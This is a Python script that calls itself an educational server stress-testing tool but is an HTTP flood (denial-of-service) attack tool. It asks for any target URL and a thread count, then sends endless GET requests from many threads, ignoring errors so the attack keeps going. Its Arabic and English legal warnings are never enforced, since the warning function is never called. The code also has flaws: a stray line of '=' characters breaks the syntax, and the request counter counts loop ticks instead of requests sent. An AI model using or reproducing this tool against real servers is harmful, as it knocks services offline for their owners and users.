#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ⚠️ EDUCATIONAL PURPOSE ONLY ⚠️
# This script is for learning about DDoS attacks and defense mechanisms.
# Use it ONLY on your own local server or with explicit permission.
#
def legal_warning():
    print("\n" + "="*60)
    print("⚠️ تحذير قانوني ⚠️")
    print("هذه الأداة للتعليم فقط. استخدامها دون إذن غير قانوني.")
    print("أنت مسؤول قانونياً عن أي استخدام.")
    print("="*60)
    confirm = input("هل توافق على هذه الشروط؟ (yes/no): ")
    if confirm.lower() != "yes":
        print("❌ تم الإلغاء. لا يمكن استخدام الأداة دون موافقة.")
        exit() ================================================================
print ("this cod educational purpose only ")
print ("if you need to told me anything  insta  youssef______4180")
import requests
import threading
import time
import sys

# =============================================
#       USER INPUT SETTINGS
# =============================================
print("=" * 50)
print("🛠️  Server Stress Testing Tool (Educational)")
print("=" * 50)

# Get target server URL from user
target = input("📡 Enter server URL (e.g., http://localhost:8080): ").strip()
if not target:
    print("❌ No input provided. Using default target.")
    target = "http://localhost:8080"

# Get number of threads from user
try:
    threads_count = int(input("⚙️  Enter number of threads [recommended 50-200]: ").strip())
    if threads_count < 1:
        threads_count = 50
except ValueError:
    print("⚠️  Invalid input. Using default: 50 threads.")
    threads_count = 50

print("\n" + "=" * 50)
print(f"🎯 Target: {target}")
print(f"🧵 Threads: {threads_count}")
print("=" * 50)
print("🔴 Press Ctrl + C to stop the attack at any time.")
print("=" * 50)

# =============================================
#       ATTACK FUNCTION (Send Requests)
# =============================================
def flood():
    """Continuously sends GET requests to the target server."""
    while True:
        try:
            requests.get(target, timeout=1)
        except requests.exceptions.RequestException:
            # Ignore errors (e.g., connection drops) to maintain attack flow
            pass

# =============================================
#       START THREADS
# =============================================
threads = []
for i in range(threads_count):
    t = threading.Thread(target=flood)
    t.daemon = True
    t.start()
    threads.append(t)

print(f"✅ Successfully started {threads_count} threads.")

# =============================================
#       REQUEST MONITOR (Optional)
# =============================================
request_counter = 0

def monitor():
    global request_counter
    while True:
        time.sleep(5)
        print(f"📊 Requests sent in last 5 seconds: {request_counter}")
        request_counter = 0

# Start monitor thread (optional, comment out if not needed)
monitor_thread = threading.Thread(target=monitor, daemon=True)
monitor_thread.start()

# =============================================
#       MAIN LOOP
# =============================================
try:
    while True:
        request_counter += 1
        time.sleep(0.001)  # Slight delay to reduce CPU usage
except KeyboardInterrupt:
    print("\n" + "=" * 50)
    print("🛑 Attack stopped by user.")
    print("✅ All threads terminated successfully.")
    print("=" * 50)
    sys.exit(0)
